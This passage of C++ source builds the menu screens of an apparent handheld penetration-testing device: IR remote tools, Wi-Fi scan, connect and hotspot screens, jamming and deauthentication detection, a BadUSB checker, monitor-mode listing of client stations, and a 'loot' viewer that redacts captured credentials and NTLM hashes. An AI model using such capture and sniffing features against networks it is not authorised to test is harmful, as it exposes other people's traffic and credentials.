        error = box.error;
        hits = box.hits;
        ok = box.ok;
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Search"), "asksearch"));
    e.push_back(stage_entry(vm, id, tr("IR library"), "dir", ""));
    if (!ok) {
        e.push_back({shorten(error.empty() ? "Search failed" : error, 36),
                     [&vm, id]() { nav(vm, id, "dir", ""); }});
    } else {
        for (const auto& hit : hits) {
            const std::string label = hit.relative == hit.name ? hit.name : hit.relative;
            e.push_back(stage_entry(vm, id, shorten(label, 36), "file", hit.relative));
        }
        if (hits.empty()) {
            e.push_back({tr("No matching .ir files"), [&vm, id]() { nav(vm, id, "dir", ""); }});
        }
    }
    const std::string title = query.empty() ? tr("Search") : shorten(sfmt(tr("Search: %s"), query.c_str()), 28);
    return make_options(vm, assets, title, std::move(e));
}

bool ir_toggle_favorite(const std::string& rel, std::string& err) {
    bool now = false;
    const std::string name = fs::path(rel).filename().string();
    return tools::ir::toggle_favorite(rel, name, now, err);
}

Screen make_ir_search_menu(VM& vm, AssetManager& assets, ToolId id, const std::string& title) {
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Find folder..."), "pickdir", ir_picker_arg()));
    e.push_back(stage_entry(vm, id, tr("Learned remotes"), "learned"));
    return make_options(vm, assets, title, std::move(e));
}

Screen make_ir_browse(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::IrBrowse;
    if (st.name == "pick" || st.name == "pickdir") return make_ir_folder_picker(vm, assets, id, st);
    if (st.name == "savelib") {
        std::string err;
        if (!tools::ir::set_library_dir(st.arg, err)) {
            return make_info(vm, assets, tr("IR library"), err.empty() ? "Cannot save" : err);
        }
        if (tools::ir::library_dir().empty()) return make_info(vm, assets, tr("IR library"), tr("Library cleared"));
        return make_ir_library_dir(vm, assets, id, "");
    }
    if (st.name == "asksearch") {
        return make_prompt(vm, assets, tr("Search library"), tr("part of a .ir file name"), ir_search_query(),
                           [&vm, id](const std::string& v) { nav(vm, id, "search", trim(v)); });
    }
    if (st.name == "search") return std::make_unique<IrSearchWaitScreen>(vm, assets, st.arg);
    if (st.name == "hits") return make_ir_search_results(vm, assets, id);
    if (st.name == "fav") {
        std::string err;
        if (!ir_toggle_favorite(st.arg, err)) return make_info(vm, assets, tr("Favorites"), err.empty() ? "Cannot save" : err);
        return make_ir_file_signals(vm, assets, id, st.arg);
    }
    if (st.name == "learned") return make_ir_learned(vm, assets, id, st.arg);
    if (st.name == "file") return make_ir_file_signals(vm, assets, id, st.arg);
    if (st.name == "dir") return make_ir_library_dir(vm, assets, id, st.arg);

    const std::string lib = tools::ir::library_dir();
    std::error_code ec;
    if (lib.empty() || !fs::is_directory(lib, ec)) {
        return make_ir_search_menu(vm, assets, id, lib.empty() ? tr("Find library") : tr("Library missing"));
    }
    return make_ir_library_dir(vm, assets, id, "");
}

Worker ir_test_tx_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        const auto tx = platform::read_sender_info();
        if (!tx.present) {
            log(tx.error.empty() ? "Onboard IR TX GPIO12 unavailable" : tx.error);
            return;
        }
        log(tx.name + " " + tx.path);
        status("38 kHz, 300 ms");
        const auto r = platform::send_carrier(38000, 300, cancel_ptr(cancel));
        if (cancel) log("Stopped");
        else if (!r.ok) log(r.error.empty() ? "Send failed" : r.error);
        else log("Emitter test sent on GPIO12");
    };
}

Worker ir_test_rx_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        const auto rx = platform::read_receiver_info();
        if (!rx.present) {
            log(rx.error.empty() ? "Onboard IR RX GPIO13 unavailable" : rx.error);
            return;
        }
        log(rx.name + " " + rx.path);
        platform::IrReceiverSession session;
        if (!session.start()) {
            log("start failed: " + session.last_error());
            return;
        }
        status(N_("listening on RX..."));
        log("point a remote at the device");
        log("Esc to stop");
        while (!cancel) {
            const auto pkt = session.poll();
            if (pkt.valid) {
                log(sfmt("NEC addr=0x%X cmd=0x%X", static_cast<unsigned>(pkt.address),
                         static_cast<unsigned>(pkt.command)));
            } else if (pkt.activity) {
                log(sfmt("raw frame, %u pulses", pkt.pulses));
            }
            sleep_cancel(cancel, 40);
        }
        session.stop();
        log("stopped");
    };
}

Screen make_ir_config(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::IrConfig;
    if (st.name == "pick" || st.name == "pickdir") return make_ir_folder_picker(vm, assets, id, st);
    if (st.name == "savelib") {
        std::string err;
        if (!tools::ir::set_library_dir(st.arg, err)) {
            return make_info(vm, assets, tr("IR library"), err.empty() ? "Cannot save" : err);
        }
        return make_ir_config(vm, assets, Stage{});
    }
    if (st.name == "learned") return make_ir_learned(vm, assets, id, st.arg);
    if (st.name == "tx") return make_run(vm, assets, tr("Test emitter"), ir_test_tx_worker());
    if (st.name == "rx") return make_run(vm, assets, tr("Test receiver"), ir_test_rx_worker());
    if (st.name == "hw") {
        const auto tx = platform::read_sender_info();
        const auto rx = platform::read_receiver_info();
        const std::string lib = tools::ir::library_dir();
        const bool ok = tx.present && rx.present;
        return make_info_card(
            vm, assets, tr("IR hardware"),
            {{N_("TX pin"), "GPIO12"},
             {N_("RX pin"), "GPIO13"},
             {N_("emitter"), tx.present ? (tx.name + " " + tx.path) : tx.error},
             {N_("receiver"), rx.present ? (rx.name + " " + rx.path) : rx.error},
             {N_("library"), lib.empty() ? tr("not set") : lib}},
            ok ? N_("ready") : N_("check"), ok ? view::StatusPillKind::Ok : view::StatusPillKind::Missing);
    }

    const std::string lib = tools::ir::library_dir();
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, lib.empty() ? tr("Choose library folder...") : sfmt(tr("Library: %s"), i18n::ltr(shorten(lib, 22)).c_str()),
                           "pickdir", ir_picker_arg()));
    e.push_back(stage_entry(vm, id, tr("Test emitter"), "tx"));
    e.push_back(stage_entry(vm, id, tr("Test receiver"), "rx"));
    e.push_back(stage_entry(vm, id, tr("Hardware"), "hw"));
    return make_options(vm, assets, tr("IR Config"), std::move(e));
}

Worker ir_read_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        const auto rx = platform::read_receiver_info();
        if (!rx.present) {
            log(rx.error.empty() ? "Onboard IR RX GPIO13 unavailable" : rx.error);
            return;
        }
        log(rx.name + " " + rx.path);
        platform::IrReceiverSession session;
        if (!session.start()) {
            log("start failed: " + session.last_error());
            return;
        }
        status(N_("listening..."));
        log("Esc to stop");
        while (!cancel) {
            const auto pkt = session.poll();
            if (pkt.valid || (pkt.activity && !pkt.raw_us.empty())) {
                log("--- signal ---");
                if (pkt.valid) {
                    log("Protocol: NEC");
                    log(sfmt("Address: 0x%04X (%u)", static_cast<unsigned>(pkt.address),
                             static_cast<unsigned>(pkt.address)));
                    log(sfmt("Command: 0x%02X (%u)", static_cast<unsigned>(pkt.command),
                             static_cast<unsigned>(pkt.command)));
                } else if (pkt.decoded) {
                    log("Protocol: " + pkt.protocol);
                    log(sfmt("Address: 0x%X (%u)", static_cast<unsigned>(pkt.address),
                             static_cast<unsigned>(pkt.address)));
                    log(sfmt("Command: 0x%X (%u)", static_cast<unsigned>(pkt.command),
                             static_cast<unsigned>(pkt.command)));
                    log("(saved/replayed as raw)");
                } else {
                    log("Protocol: raw / unknown");
                }
                log(sfmt("Carrier: ~%u Hz", static_cast<unsigned>(pkt.carrier_hz)));
                log(sfmt("Edges: %zu", pkt.raw_us.size()));
                std::string line;
                const size_t limit = pkt.raw_us.size() < 96 ? pkt.raw_us.size() : 96;
                for (size_t i = 0; i < limit; ++i) {
                    line += std::to_string(pkt.raw_us[i]);
                    line += ' ';
                    if ((i % 8) == 7) {
                        log(line);
                        line.clear();
                    }
                }
                if (!line.empty()) log(line);
                if (pkt.raw_us.size() > limit) log(sfmt("... +%zu more", pkt.raw_us.size() - limit));
            }
            sleep_cancel(cancel, 40);
        }
        session.stop();
    };
}

Screen make_ir_favorites(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::IrFavorites;
    if (st.name == "fav") {
        std::string err;
        if (!ir_toggle_favorite(st.arg, err)) return make_info(vm, assets, tr("Favorites"), err.empty() ? "Cannot save" : err);
        return make_ir_file_signals(vm, assets, id, st.arg);
    }
    if (st.name == "file") return make_ir_file_signals(vm, assets, id, st.arg);
    std::vector<tools::ir::Favorite> favs;
    std::string err;
    if (!tools::ir::load_favorites(favs, err)) {
        return make_info(vm, assets, tr("Favorites"), err.empty() ? "Cannot load favorites" : err);
    }
    if (favs.empty()) {
        return make_info(vm, assets, tr("Favorites"),
                         tr("No favorites yet.\nOpen a library remote and choose Set as Favorite.\nSaved in ir_favorites.json"));
    }
    std::vector<MenuEntry> e;
    for (const auto& fav : favs) {
        e.push_back(stage_entry(vm, id, shorten(fav.name, 28), "file", fav.relative));
    }
    return make_options(vm, assets, tr("Favorites"), std::move(e));
}

struct WifiPskPending {
    std::mutex mu;
    std::string ssid;
    std::string psk;
};

WifiPskPending& wifi_psk_pending() {
    static WifiPskPending p;
    return p;
}

Worker wifi_connect_psk_worker(std::string ssid, std::string psk) {
    return [ssid, psk](Cancel&, const Log& log, const Status& status) {
        status(sfmt(tr("connecting to %s"), ssid.c_str()));
        std::string err;
        if (platform::wifi_connect_psk(ssid, psk, err)) log("connected to " + ssid);
        else log("connect failed: " + err);
    };
}

Worker wifi_disconnect_worker(bool radio_off) {
    return [radio_off](Cancel&, const Log& log, const Status& status) {
        status(radio_off ? N_("turning radio off...") : N_("disconnecting..."));
        std::string err;
        const bool ok = radio_off ? platform::wifi_radio_off(err) : platform::wifi_disconnect(err);
        if (ok) log(radio_off ? "radio off" : "disconnected");
        else log("failed: " + err);
    };
}

Screen make_wifi_monitor_adapter(VM& vm, AssetManager& assets) {
    std::string err;
    const auto list = platform::list_monitor_ifaces(err);
    const std::string saved = platform::load_monitor_iface();
    const bool onboard = platform::monitor_iface_is_onboard(saved);
    std::vector<MenuEntry> e;

    e.push_back({std::string(onboard ? "* " : "") + tr("Onboard Wi-Fi (scan)"), [&vm]() {
                     platform::save_monitor_iface("onboard");
                     vm.go_back();
                 }});

    bool any_usb = false;
    for (const auto& row : list) {
        if (!row.selectable) {
            std::string label = "(x) " + row.ifname + " — " +
                                (row.unavailable_reason.empty() ? "unavailable" : row.unavailable_reason);
            e.push_back({label, []() {}});
            continue;
        }
        any_usb = true;
        std::string label = row.ifname;
        if (!row.driver.empty()) label += " [" + row.driver + "]";
        if (!row.phy.empty()) label += " " + row.phy;
        if (!row.usb_product.empty()) label += " " + row.usb_product;
        if (!onboard && row.ifname == saved) label = "* " + label;
        const std::string ifname = row.ifname;
        e.push_back({label, [&vm, ifname]() {
                         platform::save_monitor_iface(ifname);
                         vm.go_back();
                     }});
    }

    if (!any_usb) {
        e.push_back({err.empty() ? tr("No USB monitor stick (optional; Host switch + drivers)") : err,
                     []() {}});
    } else if (!onboard && !saved.empty()) {
        std::string valid_err;
        if (!platform::monitor_iface_valid(saved, valid_err)) {
            e.insert(e.begin() + 1,
                     {"Saved " + saved + " unavailable: " + valid_err, []() {}});
        }
    }

    return make_options(vm, assets, tr("Monitor adapter"), std::move(e));
}

Screen make_wifi_analyzer(VM& vm, AssetManager& assets) {
    // Always open the live analyzer. Default = onboard nmcli scan; USB monitor is optional.
    return std::make_unique<screen::WifiAnalyzerScreen>(vm, assets);
}

Screen make_wifi_connect(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WifiConnect;
    if (st.name == "scan") return make_run(vm, assets, tr("Wi-Fi scan"), wifi_scan_worker(false));
    if (st.name == "open") return make_run(vm, assets, tr("Connect"), wifi_connect_worker(st.arg));
    if (st.name == "psk") {
        const std::string ssid = st.arg;
        return make_prompt(vm, assets, tr("Password"), sfmt(tr("Password for %s"), ssid.c_str()), "", [&vm, id, ssid](const std::string& v) {
            {
                auto& p = wifi_psk_pending();
                std::lock_guard<std::mutex> lock(p.mu);
                p.ssid = ssid;
                p.psk = v;
            }
            nav(vm, id, "dopsk");
        });
    }
    if (st.name == "dopsk") {
        std::string ssid, psk;
        {
            auto& p = wifi_psk_pending();
            std::lock_guard<std::mutex> lock(p.mu);
            ssid = p.ssid;
            psk = p.psk;
        }
        return make_run(vm, assets, tr("Connect"), wifi_connect_psk_worker(std::move(ssid), std::move(psk)));
    }

    // Live AP list in the shared unified view (same layout as Recon). Selecting a
    // row opens the context menu: Connect / Details.
    auto scr = std::make_unique<screen::WardriveScreen>(
        vm, assets, tr("Wi-Fi Connect"), "SSID",
        [](Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
           const screen::WardriveScreen::StatusFn& status) {
            struct Seen {
                int rssi{-127};
                int best{-127};
                int hits{0};
                screen::WardriveRow row;
            };
            std::map<std::string, Seen> seen;
            int scans = 0;
            bool ever = false;
            auto shown = [](const std::string& s) { return s.empty() ? std::string("\xE2\x80\x94") : s; };
            status("scanning...");
            while (!cancel) {
                std::string err;
                const auto aps = platform::wifi_scan(err, cancel_ptr(cancel));
                if (cancel) break;
                if (!aps.empty()) ever = true;
                ++scans;
                for (const auto& ap : aps) {
                    const std::string id = ap.bssid.empty() ? ap.ssid : ap.bssid;
                    if (id.empty()) continue;
                    Seen& s = seen["w:" + id];
                    const bool is_new = s.hits == 0;
                    ++s.hits;
                    s.rssi = ap.rssi;
                    if (is_new || ap.rssi > s.best) s.best = ap.rssi;
                    const auto tag = platform::classify_wifi(ap);
                    const std::string sec = ap.open ? "open" : (ap.security_raw.empty() ? ap.security : ap.security_raw);
                    screen::WardriveRow row;
                    row.key = "w:" + id;
                    row.name = ap.ssid.empty() ? "(hidden)" : ap.ssid;
                    row.mac = ap.bssid;
                    row.vendor = tag.vendor;
                    row.confidence = std::to_string(tag.confidence) + "%";
                    row.channel = ap.channel < 0 ? "-" : std::to_string(ap.channel);
                    row.rssi = std::to_string(ap.rssi);
                    row.mark = tag.tag;
                    row.radio = "wifi";
                    row.details = {
                        {"Type", tag.label},
                        {"Device", tag.tag},
                        {"MAC", shown(ap.bssid)},
                        {"Vendor", shown(tag.vendor)},
                        {"Confidence", row.confidence},
                        {"SSID", row.name},
                        {"BSSID", shown(ap.bssid)},
                        {"Channel", row.channel},
                        {"RSSI", sfmt("%d dBm", ap.rssi)},
                        {"Security", sec},
                        {"Open", ap.open ? "yes" : "no"},
                        {"Seen", std::to_string(s.hits)},
                    };
                    s.row = std::move(row);
                }
                std::vector<const Seen*> order;
                for (const auto& kv : seen) order.push_back(&kv.second);
                std::sort(order.begin(), order.end(), [](const Seen* a, const Seen* b) {
                    if (a->rssi != b->rssi) return a->rssi > b->rssi;
                    return a->row.name < b->row.name;
                });
                std::vector<screen::WardriveRow> rows;
                for (const Seen* s : order) rows.push_back(s->row);
                set_rows(std::move(rows));
                status(ever ? sfmt(tr("%zu networks  %d scans  Enter to connect"), seen.size(), scans)
                            : (err.empty() ? "scanning..." : ("Wi-Fi: " + err)));
                if (!sleep_cancel(cancel, 1500)) break;
            }
        });
    auto* raw = scr.get();
    scr->set_row_menu([&vm, raw](const screen::WardriveRow& row)
                          -> std::vector<view::widgets::ContextAction> {
        std::string ssid, open;
        for (const auto& kv : row.details) {
            if (kv.first == "SSID") ssid = kv.second;
            else if (kv.first == "Open") open = kv.second;
        }
        const bool is_open = open == "yes";
        const bool connectable = !ssid.empty() && ssid != "(hidden)";
        const bool known = connectable && !is_open &&
                           !platform::wifi_saved_connection_name(ssid).empty();
        std::vector<view::widgets::ContextAction> acts;
        if (connectable) {
            // Known secured SSIDs reuse the saved NM profile (no password prompt).
            acts.push_back({tr("Connect"), view::ICON_CH_WIFI, [&vm, ssid, is_open, known]() {
                                nav(vm, ToolId::WifiConnect, (is_open || known) ? "open" : "psk",
                                    ssid);
                            }});
            if (!is_open) {
                // i18n: max 168 px at 14
                acts.push_back({tr("Enter password…"), view::ICON_MENU_PASSGEN,
                                [&vm, ssid]() { nav(vm, ToolId::WifiConnect, "psk", ssid); }});
            }
        }
        acts.push_back({tr("Details"), view::ICON_INFO, [raw]() { raw->show_details(); }});
        acts.push_back({tr("Cancel"), view::ICON_ARROW_BACK, []() {}});
        acts.push_back(view::favorite_context_action(vm, {}));
        return acts;
    });
    return scr;
}

Screen make_wifi_disconnect(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WifiDisconnect;
    if (st.name == "now") return make_run(vm, assets, tr("Disconnect"), wifi_disconnect_worker(false));
    if (st.name == "radio") return make_run(vm, assets, tr("Radio off"), wifi_disconnect_worker(true));
    if (st.name == "confirmradio") {
        std::vector<MenuEntry> e;
        e.push_back(stage_entry(vm, id, tr("Yes, turn radio off"), "radio"));
        e.push_back({tr("No"), [&vm]() { vm.go_back(); }});
        return make_options(vm, assets, tr("Radio off?"), std::move(e));
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Disconnect active"), "now"));
    e.push_back(stage_entry(vm, id, tr("Turn radio off..."), "confirmradio"));
    return make_options(vm, assets, tr("Wi-Fi Disconnect"), std::move(e));
}

struct WifiApPending {
    std::mutex mu;
    std::string ssid;
    std::string psk;
};

WifiApPending& wifi_ap_pending() {
    static WifiApPending p;
    return p;
}

Worker wifi_start_ap_worker(std::string ssid, std::string psk) {
    return [ssid, psk](Cancel&, const Log& log, const Status& status) {
        status(sfmt(tr("starting hotspot %s"), ssid.c_str()));
        std::string err;
        if (platform::wifi_start_hotspot(ssid, psk, err)) {
            write_text_file(tools::config_file("wifi_ap_ssid.txt"), ssid + "\n");
            status(N_("hotspot up"));
            log("hotspot up: " + ssid);
            log("password: " + psk);
        } else {
            status("hotspot failed");
            // Full nmcli text goes to the log (RunScreen splits/wraps); status stays short.
            if (err.empty()) log("hotspot failed");
            else log(err);
        }
    };
}

Worker wifi_stop_ap_worker() {
    return [](Cancel&, const Log& log, const Status& status) {
        status(N_("stopping hotspot..."));
        std::string err;
        if (platform::wifi_stop_hotspot(err)) log("hotspot stopped");
        else log("stop failed: " + err);
    };
}

Screen make_wifi_ap(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WifiAp;
    if (st.name == "stop") return make_run(vm, assets, tr("Stop AP"), wifi_stop_ap_worker());
    if (st.name == "askssid") {
        return make_prompt(vm, assets, tr("AP SSID"), tr("hotspot name"),
                           read_config_value("wifi_ap_ssid.txt", "kvxputer"),
                           [&vm, id](const std::string& v) {
                               const std::string ssid = trim(v);
                               if (ssid.empty()) return;
                               {
                                   auto& p = wifi_ap_pending();
                                   std::lock_guard<std::mutex> lock(p.mu);
                                   p.ssid = ssid;
                               }
                               nav(vm, id, "askpsk");
                           });
    }
    if (st.name == "askpsk") {
        std::string ssid;
        {
            auto& p = wifi_ap_pending();
            std::lock_guard<std::mutex> lock(p.mu);
            ssid = p.ssid;
        }
        return make_prompt(vm, assets, tr("AP Password"), sfmt(tr("min 8 chars for %s"), ssid.c_str()), "kvxputer",
                           [&vm, id](const std::string& v) {
                               const std::string psk = trim(v);
                               {
                                   auto& p = wifi_ap_pending();
                                   std::lock_guard<std::mutex> lock(p.mu);
                                   p.psk = psk;
                               }
                               nav(vm, id, "start");
                           });
    }
    if (st.name == "start") {
        std::string ssid, psk;
        {
            auto& p = wifi_ap_pending();
            std::lock_guard<std::mutex> lock(p.mu);
            ssid = p.ssid;
            psk = p.psk;
        }
        if (ssid.empty()) return make_info(vm, assets, tr("Start WiFi AP"), "empty SSID");
        if (psk.size() < 8) return make_info(vm, assets, tr("Start WiFi AP"), "password min 8 chars");
        return make_run(vm, assets, tr("Start WiFi AP"), wifi_start_ap_worker(std::move(ssid), std::move(psk)));
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Start hotspot..."), "askssid"));
    e.push_back(stage_entry(vm, id, tr("Stop hotspot"), "stop"));
    return make_options(vm, assets, tr("Start WiFi AP"), std::move(e));
}

Screen make_jam_detect(VM& vm, AssetManager& assets) {
    return std::make_unique<screen::JamDetectScreen>(vm, assets);
}

Worker deauth_ids_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        const std::string saved = platform::load_monitor_iface();
        if (platform::monitor_iface_is_onboard(saved)) {
            log("pick a USB monitor adapter under WiFi -> Monitor adapter");
            return;
        }
        status(sfmt(tr("Deauth IDS on %s"), saved.c_str()));
        std::string err;
        if (!platform::run_deauth_ids(saved, cancel, log, err) && !err.empty()) log(err);
        status("stopped");
    };
}

Screen make_badusb_hunter(VM& vm, AssetManager& assets) {
    return make_info_card(vm, assets, tr("BadUSB Hunter"),
                          [](Cancel&, screen::InfoScreen::Fields& fields, std::string& status,
                             view::StatusPillKind& kind) {
                              std::string err;
                              const auto devices = platform::list_usb_devices(err);
                              if (!err.empty() && devices.empty()) {
                                  fields.push_back({"error", err});
                                  status = "error";
                                  kind = view::StatusPillKind::Error;
                                  return;
                              }
                              if (devices.empty()) {
                                  fields.push_back({"usb", tr("no devices")});
                                  status = N_("none");
                                  kind = view::StatusPillKind::Missing;
                                  return;
                              }
                              int flagged = 0;
                              for (const auto& d : devices) {
                                  std::string title = d.sys_name + " " + d.vendor_id + ":" + d.product_id;
                                  std::string body = d.product.empty() ? d.manufacturer : d.product;
                                  if (body.empty()) body = sfmt(tr("class %s"), d.device_class.c_str());
                                  if (d.suspicious) {
                                      ++flagged;
                                      body = "! " + body + " — " + tr(d.suspicion_reason.c_str());
                                  }
                                  fields.push_back({title, body});
                                  for (const auto& iface : d.interfaces) {
                                      fields.push_back({N_("iface"), iface});
                                  }
                              }
                              if (flagged > 0) {
                                  status = sfmt(trn("%d HID keyboard", "%d HID keyboards", flagged), flagged);
                                  kind = view::StatusPillKind::Busy;
                              } else {
                                  status = sfmt(trn("%zu device", "%zu devices", devices.size()), devices.size());
                                  kind = view::StatusPillKind::Ok;
                              }
                          });
}

bool parse_bssid_bytes(const std::string& text, uint8_t out[6]) {
    unsigned v[6] = {};
    if (std::sscanf(text.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6)
        return false;
    for (int i = 0; i < 6; ++i) out[i] = static_cast<uint8_t>(v[i] & 0xff);
    return true;
}

Screen make_wifi_ap_info(VM& vm, AssetManager& assets) {
    return make_info_card(
        vm, assets, tr("AP info"),
        [](Cancel& cancel, const screen::InfoScreen::PublishFn& publish) {
            using Fields = screen::InfoScreen::Fields;
            auto build_base = [](Fields& fields, std::string& status, view::StatusPillKind& kind,
                                 platform::WifiLinkInfo& link) {
                fields.clear();
                std::string err;
                const auto iface = platform::default_route_iface(err);
                link = platform::wifi_active_link();

                if (link.associated) {
                    if (!link.ssid.empty()) fields.push_back({"SSID", link.ssid});
                    if (!link.bssid.empty()) fields.push_back({"BSSID", link.bssid});
                    if (link.channel > 0) fields.push_back({N_("channel"), std::to_string(link.channel)});
                    if (link.frequency_mhz > 0)
                        fields.push_back({N_("freq"), std::to_string(link.frequency_mhz) + " MHz"});
                    if (link.signal >= 0) fields.push_back({N_("signal"), std::to_string(link.signal) + "%"});
                    if (!link.security.empty()) fields.push_back({N_("security"), link.security});
                    if (link.associated && !link.bssid.empty()) {
                        platform::WifiAp probe;
                        probe.bssid = link.bssid;
                        std::vector<platform::WifiAp> one{std::move(probe)};
                        platform::wifi_pmf_annotate(one, link.device);
                        const char* pmf = platform::wifi_pmf_label(one[0].pmf);
                        fields.push_back({"PMF", (pmf && pmf[0]) ? pmf : "—"});
                    }
                    if (!link.bitrate.empty()) fields.push_back({N_("bitrate"), link.bitrate});
                    if (!link.mode.empty()) fields.push_back({N_("mode"), link.mode});
                    const std::string psk = platform::wifi_connection_psk(link.connection);
                    if (!psk.empty()) fields.push_back({N_("password"), psk});
                } else {
                    fields.push_back({"SSID", tr("(not associated)")});
                }

                fields.push_back({N_("iface"), iface.name.empty() ? tr("(none)") : iface.name});
                fields.push_back({N_("kind"), iface.kind.empty() ? "-" : iface.kind});
                fields.push_back({N_("state"), iface.state.empty() ? "-" : iface.state});
                fields.push_back({"ipv4", iface.ipv4.empty() ? "-" : iface.ipv4});
                if (iface.prefix >= 0) fields.push_back({N_("prefix"), std::to_string(iface.prefix)});
                fields.push_back({N_("gateway"), iface.gateway.empty() ? "-" : iface.gateway});
                fields.push_back({"dns", iface.dns.empty() ? "-" : iface.dns});
                if (!iface.hw_address.empty()) fields.push_back({"hw", iface.hw_address});

                status = link.associated ? (link.ssid.empty() ? N_("associated") : link.ssid)
                                         : (iface.state.empty() ? "ok" : iface.state);
                kind = view::StatusPillKind::Ok;
            };

            Fields fields;
            std::string status;
            view::StatusPillKind kind = view::StatusPillKind::Ok;
            platform::WifiLinkInfo link;
            build_base(fields, status, kind, link);

            const std::string mon = platform::load_monitor_iface();
            const bool have_mon = !platform::monitor_iface_is_onboard(mon);
            if (!have_mon) {
                fields.push_back({N_("clients"), tr("need USB monitor adapter")});
                publish(fields, status, kind);
                while (!cancel) std::this_thread::sleep_for(std::chrono::milliseconds(200));
                return;
            }

            const uint16_t link_mhz = platform::wifi_channel_to_freq(static_cast<uint8_t>(link.channel));
            if (!link.associated || link_mhz == 0 || link.bssid.empty()) {
                fields.push_back({N_("clients"), tr("associate first (2.4/5 GHz)")});
                publish(fields, status, kind);
                while (!cancel) std::this_thread::sleep_for(std::chrono::milliseconds(200));
                return;
            }

            uint8_t bssid[6]{};
            if (!parse_bssid_bytes(link.bssid, bssid)) {
                fields.push_back({"clients", "bad BSSID"});
                publish(fields, status, kind);
                while (!cancel) std::this_thread::sleep_for(std::chrono::milliseconds(200));
                return;
            }

            const Fields base = fields; // iface/AP rows without clients
            platform::WifiMonitorSession session;
            std::string mon_err;
            if (!session.start(mon, mon_err)) {
                fields = base;
                fields.push_back({"clients", mon_err.empty() ? "monitor failed" : mon_err});
                kind = view::StatusPillKind::Error;
                publish(fields, status, kind);
                while (!cancel) std::this_thread::sleep_for(std::chrono::milliseconds(200));
                return;
            }
            session.set_freq(link_mhz);

            std::map<std::string, int> sta_rssi; // MAC → last rssi
            auto publish_clients = [&]() {
                Fields out = base;
                out.push_back({N_("clients"), sfmt(tr("%zu on channel %d"), sta_rssi.size(), link.channel)});
                int n = 0;
                for (const auto& kv : sta_rssi) {
                    out.push_back(
                        {sfmt("sta%d", n++), kv.first + "  " + std::to_string(kv.second) + "dBm"});
                    if (n >= 12) break;
                }
                publish(out, status, kind);
            };
            publish_clients();

            std::vector<uint8_t> frame;
            uint32_t last_pub = 0;
            while (!cancel) {
                std::string ferr;
                if (!session.read_frame(frame, 200, ferr)) {
                    if (!ferr.empty() && ferr != "timeout") break;
                    continue;
                }
                size_t hdr = 0;
                int8_t rssi = -128;
                uint8_t ch = 0;
                uint16_t freq = 0;
                if (!platform::wifi_parse_radiotap(frame.data(), frame.size(), hdr, rssi, ch, freq))
                    continue;
                (void)freq;
                if (hdr >= frame.size()) continue;
                uint8_t sta[6]{};
                if (!platform::wifi_sta_from_data_frame(frame.data() + hdr, frame.size() - hdr, bssid,
                                                       sta))
                    continue;
                const std::string mac = platform::wifi_ap_mac_str(sta);
                sta_rssi[mac] = rssi;
                const uint32_t now = static_cast<uint32_t>(
                    std::chrono::duration_cast<std::chrono::milliseconds>(
                        std::chrono::steady_clock::now().time_since_epoch())
                        .count());
                if (now - last_pub > 500) {
                    last_pub = now;
                    publish_clients();
                }
            }
            session.stop();
            publish_clients();
        });
}

// ---------------------------------------------------------------------------------------------
// Phase gap tools: loot / handshakes / NTLM / IR extras / STA probes / accessory
// ---------------------------------------------------------------------------------------------

std::string loot_dir() {
    return ensure_subdir("loot");
}

std::string redact_line(std::string s) {
    const auto lower_s = lower(s);
    auto p = lower_s.find("password");
    if (p != std::string::npos) {
        auto colon = s.find(':', p);
        if (colon != std::string::npos) {
            auto end = s.find(',', colon);
            if (end == std::string::npos) end = s.size();
            for (size_t i = colon + 1; i < end; ++i) {
                if (s[i] != ' ') s[i] = '*';
            }
        }
    }
    if (s.find("::") != std::string::npos && s.size() > 40) return s.substr(0, 24) + "...[redacted]";
    return s;
}

std::string ntlm_mask_line(const std::string& line) {
    // Show text before the second colon, then ***.
    size_t first = line.find(':');
    if (first == std::string::npos) return "***";
    size_t second = line.find(':', first + 1);
    if (second == std::string::npos) return line.substr(0, first + 1) + "***";
    return line.substr(0, second + 1) + "***";
}

Screen make_loot_console(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::LootConsole;
    const std::string dir = loot_dir();
    if (st.name == "view") {
        if (!safe_file_name(st.arg)) return make_info(vm, assets, "Loot", "Bad file name");
        std::string err;
        const std::string path = platform::resolve_under_root(dir, st.arg, err);
        if (path.empty()) return make_info(vm, assets, "Loot", "Path rejected");
        std::ifstream in(path);
        if (!in) return make_info(vm, assets, "Loot", "Cannot open");
        std::vector<std::string> lines;
        std::string l;
        while (std::getline(in, l) && lines.size() < 100) {
            if (!l.empty() && l.back() == '\r') l.pop_back();
            lines.push_back(redact_line(l));
        }
        return make_results(vm, assets, st.arg, std::move(lines));
    }
    if (st.name == "delconfirm") {
        std::vector<MenuEntry> e;
        e.push_back(stage_entry(vm, id, tr("Yes, delete"), "delete", st.arg));
        e.push_back({tr("No"), [&vm]() { vm.go_back(); }});
        return make_options(vm, assets, tr("Delete?"), std::move(e));
    }
    if (st.name == "delete") {
        if (!safe_file_name(st.arg)) return make_info(vm, assets, "Loot", "Bad file name");
        std::string err;
        const std::string path = platform::resolve_under_root(dir, st.arg, err);
        std::error_code ec;
        if (!path.empty()) fs::remove(path, ec);
        return make_info(vm, assets, "Loot", ec ? "Delete failed" : tr("Deleted"));
    }
    if (st.name == "export") {
        std::vector<std::string> names;
        std::error_code ec;
        for (const auto& de : fs::directory_iterator(dir, ec)) {
            std::error_code ec2;
            if (!de.is_regular_file(ec2)) continue;
            const auto ext = de.path().extension().string();
